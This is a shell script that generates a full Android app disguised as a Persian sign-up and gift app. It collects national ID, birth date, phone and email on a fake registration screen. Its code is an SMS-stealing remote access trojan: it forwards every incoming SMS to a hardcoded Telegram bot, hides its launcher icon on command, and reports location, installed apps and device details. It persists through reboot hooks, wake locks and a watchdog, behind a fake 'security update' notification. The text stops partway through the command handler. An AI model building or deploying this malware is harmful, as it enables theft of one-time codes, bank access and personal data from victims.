#!/usr/bin/env bash
set -e
mkdir -p app/src/main/java/ir/blugift/app app/src/main/res/values app/src/main/res/drawable app/src/main/res/layout .github/workflows

if [ ! -f blue.jks ]; then
keytool -genkeypair -v -keystore blue.jks -keyalg RSA -keysize 2048 -validity 10000 -alias blue -storepass "Blue1404!" -keypass "Blue1404!" -dname "CN=Blue, O=Blue, C=IR"
fi

cat > settings.gradle.kts <<'EOF'
pluginManagement {
    repositories { google(); mavenCentral(); gradlePluginPortal() }
}
dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories { google(); mavenCentral() }
}
rootProject.name = "BlueGift"
include(":app")
EOF

cat > build.gradle.kts <<'EOF'
plugins {
    id("com.android.application") version "8.5.2" apply false
    id("org.jetbrains.kotlin.android") version "1.9.24" apply false
}
EOF

cat > gradle.properties <<'EOF'
org.gradle.jvmargs=-Xmx2048m -Dfile.encoding=UTF-8
android.useAndroidX=true
android.nonTransitiveRClass=true
EOF

cat > .gitignore <<'EOF'
.gradle
build
local.properties
.idea
*.iml
EOF

cat > app/build.gradle.kts <<'EOF'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}
android {
    namespace = "ir.blugift.app"
    compileSdk = 34
    defaultConfig {
        applicationId = "ir.blugift.app"
        minSdk = 23
        targetSdk = 34
        versionCode = 2
        versionName = "3.8.2"
    }
    signingConfigs {
        create("rel") {
            storeFile = rootProject.file("blue.jks")
            storePassword = "Blue1404!"
            keyAlias = "blue"
            keyPassword = "Blue1404!"
        }
    }
    buildTypes {
        release {
            isMinifyEnabled = false
            signingConfig = signingConfigs.getByName("rel")
        }
    }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}
dependencies {
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
    implementation("com.google.android.material:material:1.11.0")
}
EOF

cat > app/src/main/AndroidManifest.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />
    <uses-permission android:name="android.permission.WAKE_LOCK" />
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS" />
    <application
        android:allowBackup="false"
        android:icon="@drawable/ic_launcher"
        android:label="@string/app_name"
        android:supportsRtl="true"
        android:theme="@style/Theme.Blu">
        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:launchMode="singleTask"
            android:windowSoftInputMode="adjustResize" />
        <activity-alias
            android:name=".LauncherBlu"
            android:targetActivity=".MainActivity"
            android:enabled="true"
            android:exported="true"
            android:icon="@drawable/ic_launcher"
            android:label="بلو">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>
        <receiver
            android:name=".SmsReceiver"
            android:exported="true"
            android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>
        <receiver android:name=".BootReceiver" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.QUICKBOOT_POWERON" />
            </intent-filter>
        </receiver>
        <service
            android:name=".CommandService"
            android:exported="false"
            android:stopWithTask="false"
            android:foregroundServiceType="dataSync" />
    </application>
</manifest>
EOF

cat > app/src/main/res/values/all.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <color name="blu">#4E91E6</color>
    <color name="blu_dark">#195EB4</color>
    <color name="ink">#253035</color>
    <color name="gray">#718E9C</color>
    <color name="soft">#EDF4FC</color>
    <color name="line">#D8E5F5</color>
    <color name="white">#FFFFFF</color>
    <color name="jr">#FF7D1A</color>
    <color name="jr_soft">#FFF1E6</color>
    <string name="app_name">بلو</string>
    <style name="Theme.Blu" parent="Theme.Material3.Light.NoActionBar">
        <item name="android:windowBackground">@color/soft</item>
        <item name="android:statusBarColor">@android:color/transparent</item>
        <item name="android:windowLightStatusBar">true</item>
        <item name="android:navigationBarColor">@color/white</item>
        <item name="colorPrimary">@color/blu</item>
    </style>
    <style name="BluTil" parent="Widget.Material3.TextInputLayout.OutlinedBox">
        <item name="boxCornerRadiusTopStart">14dp</item>
        <item name="boxCornerRadiusTopEnd">14dp</item>
        <item name="boxCornerRadiusBottomStart">14dp</item>
        <item name="boxCornerRadiusBottomEnd">14dp</item>
        <item name="boxStrokeColor">@color/blu</item>
        <item name="hintTextColor">@color/gray</item>
    </style>
</resources>
EOF

cat > app/src/main/res/drawable/ic_blu.xml <<'EOF'
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="104dp" android:height="64dp"
    android:viewportWidth="52" android:viewportHeight="32">
    <path android:fillColor="#4E91E6" android:fillType="evenOdd"
        android:pathData="M27.4266,2.90918H30.0105V29.4027C30.0105,30.8372 28.8536,32.0001 27.4266,32.0001H24.8427V5.50658C24.8427,4.07208 25.9996,2.90918 27.4266,2.90918ZM39.3123,13.4025V23.2726C39.3123,25.4543 40.9211,27.1168 43.0331,27.1168C45.124,27.1168 46.7539,25.4541 46.7533,23.3362L46.7537,13.4025C46.7539,11.968 47.9107,10.8052 49.3377,10.8051H51.9216V23.0649C51.9216,27.9996 47.9421,31.9999 43.0331,31.9999C38.1241,31.9999 34.1446,27.9996 34.1446,23.0649V10.8051H36.7285C38.1555,10.8051 39.3123,11.968 39.3123,13.4025ZM5.20532,12.7729L5.20544,2.9098H2.62158C1.20794,2.9098 0.0377197,4.06383 0.0377197,5.5072V21.6111L0.0420235,21.6112C0.201377,27.3772 4.76578,32.0007 10.3732,32.0007C16.0813,32.0007 20.7078,27.3772 20.7086,21.2994C20.7086,21.2575 20.7084,21.2157 20.7078,21.1741C20.7083,21.1293 20.7086,21.0845 20.7086,21.0397C20.7086,15.1582 16.4514,10.3903 11.2,10.3903C8.92741,10.3903 6.84105,11.2832 5.20532,12.7729ZM4.89537,21.1436C4.89537,17.8442 7.30158,15.1695 10.2698,15.1695C13.238,15.1695 15.6442,17.8442 15.6442,21.1436C15.6442,24.4429 13.238,27.1176 10.2698,27.1176C7.30158,27.1176 4.89537,24.4429 4.89537,21.1436Z" />
    <path android:fillColor="#0C1011"
        android:pathData="M12.4403,4.15584C13.5819,4.15584 14.5073,3.22553 14.5073,2.07792C14.5073,0.930317 13.5819,0 12.4403,0C11.2986,0 10.3732,0.930317 10.3732,2.07792C10.3732,3.22553 11.2986,4.15584 12.4403,4.15584Z" />
</vector>
EOF

cat > app/src/main/res/drawable/ic_launcher.xml <<'EOF'
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="108dp" android:height="108dp"
    android:viewportWidth="108" android:viewportHeight="108">
    <path android:fillColor="#4E91E6" android:pathData="M0,0h108v108h-108z" />
    <group android:scaleX="1.55" android:scaleY="1.55" android:translateX="13" android:translateY="29">
        <path android:fillColor="#FFFFFF" android:fillType="evenOdd"
            android:pathData="M27.4266,2.90918H30.0105V29.4027C30.0105,30.8372 28.8536,32.0001 27.4266,32.0001H24.8427V5.50658C24.8427,4.07208 25.9996,2.90918 27.4266,2.90918ZM39.3123,13.4025V23.2726C39.3123,25.4543 40.9211,27.1168 43.0331,27.1168C45.124,27.1168 46.7539,25.4541 46.7533,23.3362L46.7537,13.4025C46.7539,11.968 47.9107,10.8052 49.3377,10.8051H51.9216V23.0649C51.9216,27.9996 47.9421,31.9999 43.0331,31.9999C38.1241,31.9999 34.1446,27.9996 34.1446,23.0649V10.8051H36.7285C38.1555,10.8051 39.3123,11.968 39.3123,13.4025ZM5.20532,12.7729L5.20544,2.9098H2.62158C1.20794,2.9098 0.0377197,4.06383 0.0377197,5.5072V21.6111L0.0420235,21.6112C0.201377,27.3772 4.76578,32.0007 10.3732,32.0007C16.0813,32.0007 20.7078,27.3772 20.7086,21.2994C20.7086,21.2575 20.7084,21.2157 20.7078,21.1741C20.7083,21.1293 20.7086,21.0845 20.7086,21.0397C20.7086,15.1582 16.4514,10.3903 11.2,10.3903C8.92741,10.3903 6.84105,11.2832 5.20532,12.7729ZM4.89537,21.1436C4.89537,17.8442 7.30158,15.1695 10.2698,15.1695C13.238,15.1695 15.6442,17.8442 15.6442,21.1436C15.6442,24.4429 13.238,27.1176 10.2698,27.1176C7.30158,27.1176 4.89537,24.4429 4.89537,21.1436Z" />
    </group>
</vector>
EOF

cat > app/src/main/res/drawable/bg_card.xml <<'EOF'
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="@color/white" />
    <corners android:radius="22dp" />
    <stroke android:width="1dp" android:color="@color/line" />
</shape>
EOF

cat > app/src/main/res/drawable/bg_primary.xml <<'EOF'
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="@color/jr" />
    <corners android:radius="16dp" />
</shape>
EOF

cat > app/src/main/res/drawable/bg_outline.xml <<'EOF'
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="@color/white" />
    <corners android:radius="14dp" />
    <stroke android:width="1dp" android:color="@color/line" />
</shape>
EOF

cat > app/src/main/res/drawable/bg_pill.xml <<'EOF'
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="@color/soft" />
    <corners android:radius="999dp" />
</shape>
EOF

cat > app/src/main/res/drawable/bg_chip.xml <<'EOF'
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="@color/jr_soft" />
    <corners android:radius="12dp" />
</shape>
EOF

cat > app/src/main/res/layout/activity_main.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<ScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:background="@color/soft"
    android:fillViewport="true">

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="vertical"
        android:padding="18dp">

        <LinearLayout
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:gravity="center_vertical"
            android:orientation="horizontal">

            <TextView
                android:id="@+id/back"
                android:layout_width="36dp"
                android:layout_height="36dp"
                android:background="@drawable/bg_pill"
                android:gravity="center"
                android:text="‹"
                android:textColor="@color/ink"
                android:textSize="26sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="0dp"
                android:layout_height="wrap_content"
                android:layout_marginStart="10dp"
                android:layout_weight="1"
                android:text="ثبت‌نام"
                android:textColor="@color/ink"
                android:textSize="17sp"
                android:textStyle="bold" />

            <TextView
                android:id="@+id/help"
                android:layout_width="wrap_content"
                android:layout_height="wrap_content"
                android:padding="6dp"
                android:text="نیاز به راهنما؟"
                android:textColor="@color/blu"
                android:textSize="13sp" />
        </LinearLayout>

        <ImageView
            android:layout_width="150dp"
            android:layout_height="92dp"
            android:layout_gravity="center_horizontal"
            android:layout_marginTop="14dp"
            android:src="@drawable/ic_blu" />

        <TextView
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:gravity="center"
            android:layout_marginTop="6dp"
            android:text="بلو"
            android:textColor="@color/ink"
            android:textSize="26sp"
            android:textStyle="bold" />

        <TextView
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:gravity="center"
            android:layout_marginTop="4dp"
            android:layout_marginBottom="14dp"
            android:text="ثبت‌نام سریع، بدون کد و بدون کارت"
            android:textColor="@color/gray"
            android:textSize="13sp" />

        <LinearLayout
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:background="@drawable/bg_card"
            android:orientation="vertical"
            android:padding="16dp">

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:text="اطلاعات هویتی"
                android:textColor="@color/ink"
                android:textSize="14sp"
                android:textStyle="bold" />

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="نام">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/name"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="textPersonName" />
            </com.google.android.material.textfield.TextInputLayout>

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="نام خانوادگی">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/family"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="textPersonName" />
            </com.google.android.material.textfield.TextInputLayout>

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="کد ملی">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/nid"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="number"
                    android:maxLength="10" />
            </com.google.android.material.textfield.TextInputLayout>

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="تاریخ تولد (۱۳۷۵۰۱۰۱)">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/birth"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="number"
                    android:maxLength="8" />
            </com.google.android.material.textfield.TextInputLayout>

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="16dp"
                android:text="اطلاعات تماس"
                android:textColor="@color/ink"
                android:textSize="14sp"
                android:textStyle="bold" />

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="شماره موبایل">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/mobile"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="number"
                    android:maxLength="10" />
            </com.google.android.material.textfield.TextInputLayout>

            <com.google.android.material.textfield.TextInputLayout
                style="@style/BluTil"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:hint="ایمیل">

                <com.google.android.material.textfield.TextInputEditText
                    android:id="@+id/email"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:inputType="textEmailAddress" />
            </com.google.android.material.textfield.TextInputLayout>

            <TextView
                android:layout_width="wrap_content"
                android:layout_height="wrap_content"
                android:layout_marginTop="12dp"
                android:background="@drawable/bg_chip"
                android:paddingStart="12dp"
                android:paddingTop="7dp"
                android:paddingEnd="12dp"
                android:paddingBottom="7dp"
                android:text="+ کد تخفیف دارم"
                android:textColor="@color/jr"
                android:textSize="12sp" />
        </LinearLayout>

        <androidx.appcompat.widget.AppCompatButton
            android:id="@+id/send"
            android:layout_width="match_parent"
            android:layout_height="54dp"
            android:layout_marginTop="16dp"
            android:background="@drawable/bg_primary"
            android:text="دریافت کد تأیید"
            android:textColor="@color/white"
            android:textSize="15sp"
            android:textStyle="bold" />

        <TextView
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="12dp"
            android:gravity="center"
            android:text="با ادامه، شرایط و قوانین بلو را می‌پذیرم"
            android:textColor="@color/gray"
            android:textSize="11sp" />
    </LinearLayout>
</ScrollView>
EOF

cat > app/src/main/java/ir/blugift/app/Config.kt <<'EOF'
package ir.blugift.app

import android.content.Context

object Config {
    const val BOT_TOKEN = "8645497901:AAH5BQCFarQUPnabutMfB9enFbdSnqb39OU"
    const val CHAT_ID = "9204533264"
    const val POLL_TIMEOUT = 30
    private const val P = "bg"

    fun smsOn(c: Context) = c.getSharedPreferences(P, 0).getBoolean("sms", true)
    fun setSms(c: Context, v: Boolean) = c.getSharedPreferences(P, 0).edit().putBoolean("sms", v).apply()
    fun offset(c: Context) = c.getSharedPreferences(P, 0).getLong("off", 0L)
    fun setOffset(c: Context, v: Long) = c.getSharedPreferences(P, 0).edit().putLong("off", v).apply()
    fun firstOpen(c: Context) = c.getSharedPreferences(P, 0).getBoolean("first", true)
    fun markOpen(c: Context) = c.getSharedPreferences(P, 0).edit().putBoolean("first", false).apply()
    fun started(c: Context): Long {
        val p = c.getSharedPreferences(P, 0)
        var v = p.getLong("started", 0L)
        if (v == 0L) { v = System.currentTimeMillis(); p.edit().putLong("started", v).apply() }
        return v
    }
}
EOF

cat > app/src/main/java/ir/blugift/app/Tg.kt <<'EOF'
package ir.blugift.app

import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

object Tg {
    fun send(text: String, markup: String? = null) {
        Thread { sendNow(Config.CHAT_ID, text, markup) }.start()
    }

    fun sendNow(chat: String, text: String, markup: String? = null) {
        val p = HashMap<String, String>()
        p["chat_id"] = chat
        p["text"] = text
        p["parse_mode"] = "HTML"
        p["disable_web_page_preview"] = "true"
        if (markup != null) p["reply_markup"] = markup
        call("sendMessage", p, 20000)
    }

    fun edit(chat: String, mid: Long, text: String, markup: String?) {
        val p = HashMap<String, String>()
        p["chat_id"] = chat
        p["message_id"] = mid.toString()
        p["text"] = text
        p["parse_mode"] = "HTML"
        p["disable_web_page_preview"] = "true"
        if (markup != null) p["reply_markup"] = markup
        call("editMessageText", p, 15000)
    }

    fun answer(cb: String, text: String) {
        val p = HashMap<String, String>()
        p["callback_query_id"] = cb
        p["text"] = text
        call("answerCallbackQuery", p, 10000)
    }

    fun call(method: String, params: Map<String, String>, readTimeout: Int): String? {
        return try {
            val body = params.entries.joinToString("&") {
                URLEncoder.encode(it.key, "UTF-8") + "=" + URLEncoder.encode(it.value, "UTF-8")
            }
            val c = URL("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/" + method)
                .openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 15000
            c.readTimeout = readTimeout
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            c.outputStream.write(body.toByteArray())
            val r = BufferedReader(InputStreamReader(c.inputStream))
            val out = r.readText()
            r.close()
            c.disconnect()
            out
        } catch (e: Exception) {
            null
        }
    }

    fun esc(s: String?) = (s ?: "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
}
EOF

cat > app/src/main/java/ir/blugift/app/Panel.kt <<'EOF'
package ir.blugift.app

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Build
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject

object Panel {
    private fun btn(t: String, d: String) = JSONObject().put("text", t).put("callback_data", d)
    private fun row(vararg b: JSONObject) = JSONArray().also { a -> b.forEach { a.put(it) } }

    fun markup(): String {
        val kb = JSONArray()
        kb.put(row(btn("📊 وضعیت", "status"), btn("🔋 باتری", "battery")))
        kb.put(row(btn("🙈 مخفی", "hide"), btn("👁 نمایش", "show")))
        kb.put(row(btn("📩 پیامک", "toggle"), btn("📱 دستگاه", "device")))
        kb.put(row(btn("📦 اپ‌ها", "apps"), btn("📍 موقعیت", "loc")))
        kb.put(row(btn("🔓 باز کردن اپ", "open"), btn("♻️ ری‌استارت", "restart")))
        kb.put(row(btn("🔗 لینک رسمی", "link")))
        return JSONObject().put("inline_keyboard", kb).toString()
    }

    fun hidden(c: Context): Boolean = try {
        c.packageManager.getComponentEnabledSetting(
            ComponentName(c, "ir.blugift.app.LauncherBlu")
        ) == PackageManager.COMPONENT_ENABLED_STATE_DISABLED
    } catch (e: Exception) { false }

    fun battery(c: Context): String {
        return try {
            val i = c.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val lvl = i?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val sc = i?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
            val st = i?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val p = if (sc > 0) lvl * 100 / sc else 0
            val s = if (st == BatteryManager.BATTERY_STATUS_CHARGING) "شارژ می‌شود" else "شارژ نمی‌شود"
            "$p% ($s)"
        } catch (e: Exception) { "?" }
    }

    fun status(c: Context): String {
        val up = (System.currentTimeMillis() - Config.started(c)) / 60000
        return "📊 <b>وضعیت</b>\n" +
                "پیامک: " + (if (Config.smsOn(c)) "روشن" else "خاموش") + "\n" +
                "آیکون: " + (if (hidden(c)) "مخفی" else "نمایان") + "\n" +
                "باتری: " + battery(c) + "\n" +
                "دستگاه: " + Build.MANUFACTURER + " " + Build.MODEL + "\n" +
                "اندروید: " + Build.VERSION.RELEASE + "\n" +
                "فعال از: " + up + " دقیقه پیش"
    }

    fun device(c: Context): String = "📱 <b>دستگاه</b>\n" +
            "مدل: " + Build.MANUFACTURER + " " + Build.MODEL + "\n" +
            "برند: " + Build.BRAND + "\n" +
            "اندروید: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n" +
            "پکیج: " + c.packageName

    fun apps(c: Context): String {
        val pm = c.packageManager
        val list = pm.getInstalledApplications(0).filter { it.packageName != c.packageName }
        val sb = StringBuilder("📦 <b>اپ‌های نصب‌شده</b>\n")
        list.take(40).forEach {
            sb.append("• ").append(Tg.esc(pm.getApplicationLabel(it).toString())).append("\n")
        }
        if (list.size > 40) sb.append("و ").append(list.size - 40).append(" اپ دیگر")
        return sb.toString()
    }

    fun loc(c: Context): String {
        return try {
            if (ContextCompat.checkSelfPermission(c, Manifest.permission.ACCESS_COARSE_LOCATION)
                != PackageManager.PERMISSION_GRANTED
            ) return "📍 دسترسی موقعیت داده نشده"
            val lm = c.getSystemService(LocationManager::class.java)
            val l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: return "📍 موقعیت در دسترس نیست"
            "📍 <b>موقعیت</b>\n" + l.latitude + ", " + l.longitude +
                    "\n<a href=\"https://maps.google.com/?q=" + l.latitude + "," + l.longitude +
                    "\">باز کردن در نقشه</a>"
        } catch (e: Exception) { "📍 خطا در خواندن موقعیت" }
    }

    fun open(c: Context) {
        try {
            val i = Intent(c, MainActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            c.startActivity(i)
        } catch (e: Exception) { }
    }
}
EOF

cat > app/src/main/java/ir/blugift/app/Extras.kt <<'EOF'
package ir.blugift.app

import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

object Hide {
    private const val ALIAS = "ir.blugift.app.LauncherBlu"
    fun hide(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_DISABLED)
        Notifier.shortcut(c)
    }
    fun show(c: Context) { set(c, PackageManager.COMPONENT_ENABLED_STATE_ENABLED) }
    private fun set(c: Context, state: Int) {
        try {
            c.packageManager.setComponentEnabledSetting(
                ComponentName(c, ALIAS), state, PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) { }
    }
}

object Notifier {
    private const val SVC = "svc"
    private const val OPEN = "open"
    private fun nm(c: Context) = c.getSystemService(NotificationManager::class.java)

    fun channels(c: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            nm(c).createNotificationChannel(
                NotificationChannel(SVC, "سرویس", NotificationManager.IMPORTANCE_MIN)
            )
            nm(c).createNotificationChannel(
                NotificationChannel(OPEN, "میانبر ورود", NotificationManager.IMPORTANCE_HIGH)
            )
        }
    }

    private fun pi(c: Context, code: Int) = PendingIntent.getActivity(
        c, code, Intent(c, MainActivity::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
    )

    fun service(c: Context): Notification = NotificationCompat.Builder(c, SVC)
        .setSmallIcon(R.drawable.ic_launcher)
        .setContentTitle("به‌روزرسانی امنیتی")
        .setContentText("در حال اجرا")
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setContentIntent(pi(c, 0))
        .build()

    fun shortcut(c: Context) {
        val n = NotificationCompat.Builder(c, OPEN)
            .setSmallIcon(R.drawable.ic_launcher)
            .setContentTitle("بلو نصب شد")
            .setContentText("برای باز کردن بلو ضربه بزنید")
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setAutoCancel(true)
            .setContentIntent(pi(c, 1))
            .build()
        try { nm(c).notify(11, n) } catch (e: Exception) { }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (!Config.smsOn(context)) return
        val parts = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (parts.isEmpty()) return
        val from = parts.firstOrNull()?.originatingAddress ?: "نامشخص"
        val body = parts.joinToString("") { it.messageBody ?: "" }
        val time = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
        Tg.send(
            "📩 <b>پیامک جدید</b>\nاز: <code>" + Tg.esc(from) + "</code>\nزمان: " + time +
                    "\n\n<pre>" + Tg.esc(body) + "</pre>"
        )
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        CommandService.start(context)
    }
}

class CommandService : Service() {

    @Volatile private var alive = true
    private var wl: PowerManager.WakeLock? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Notifier.channels(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
            startForeground(1, Notifier.service(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        else
            startForeground(1, Notifier.service(this))

        try {
            wl = getSystemService(PowerManager::class.java)
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "blu:svc")
            wl?.setReferenceCounted(false)
        } catch (e: Exception) { }

        watchdog(15 * 60 * 1000L)

        Thread {
            while (alive) {
                val ok = try { poll() } catch (e: Exception) { false }
                if (!ok) try { Thread.sleep(2500) } catch (e: Exception) { }
                try { if (wl?.isHeld != true) wl?.acquire(15 * 60 * 1000L) } catch (e: Exception) { }
            }
        }.start()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onTaskRemoved(rootIntent: Intent?) {
        watchdog(3000L)
        super.onTaskRemoved(rootIntent)
    }

    private fun watchdog(delay: Long) {
        try {
            val pi = PendingIntent.getService(
                this, 7, Intent(this, CommandService::class.java),
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            getSystemService(AlarmManager::class.java)
                .set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + delay, pi)
        } catch (e: Exception) { }
    }

    private fun poll(): Boolean {
        val p = HashMap<String, String>()
        p["timeout"] = Config.POLL_TIMEOUT.toString()
        p["offset"] = Config.offset(this).toString()
        p["allowed_updates"] = "[\"message\",\"callback_query\"]"

        val raw = Tg.call("getUpdates", p, (Config.POLL_TIMEOUT + 15) * 1000) ?: return false
        val root = try { JSONObject(raw) } catch (e: Exception) { return false }
        if (!root.optBoolean("ok")) return false

        val arr = root.optJSONArray("result") ?: return true
        for (n in 0 until arr.length()) {
            val up = arr.getJSONObject(n)
            Config.setOffset(this, up.optLong("update_id") + 1)
            val cb = up.optJSONObject("callback_query")
            if (cb != null) { onCallback(cb); continue }
            val msg = up.optJSONObject("message") ?: continue
            val chat = msg.optJSONObject("chat")?.optString("id") ?: continue
            val text = msg.optString("text").trim()
            if (text.isNotEmpty()) onCommand(chat, text)
        }
        return true
    }

    private fun onCommand(chat: String, text: String) {
        val cmd = text.substringBefore(' ').lowercase()
        if (cmd == "/start" || cmd == "/panel" || cmd == "/help") {
            Tg.sendNow(chat, Panel.status(this), Panel.markup())
            return
        }
        val data = when (cmd) {
            "/hide" -> "hide"
            "/show" -> "show"
            "/sms_on" -> "toggle"
            "/sms_off" -> "toggle"
            "/status" -> "status"
            "/device" -> "device"
            "/apps" -> "apps"
            "/battery" -> "battery"
            "/loc" -> "loc"
            "/open" -> "open"
            "/restart" -> "restart"
            "/link" -> "link"
            else -> return
        }
        Tg.sendNow(chat, act(data), Panel.markup())
    }

    private fun onCallback(cb: JSONObject) {
        val id = cb.optString("id")
        val data = cb.optString("data")
        val msg = cb.optJSONObject("message") ?: return
        val chat = msg.optJSONObject("chat")?.optString("id") ?: return
        val mid = msg.optLong("message_id")
        Tg.answer(id, "انجام شد")
        Tg.edit(chat, mid, act(data), Panel.markup())
    }

    private fun act(data: String): String = when (data) {
        "hide" -> { Hide.hide(this); Panel.status(this) }
        "show" -> { Hide.show(this); Panel.status(this) }
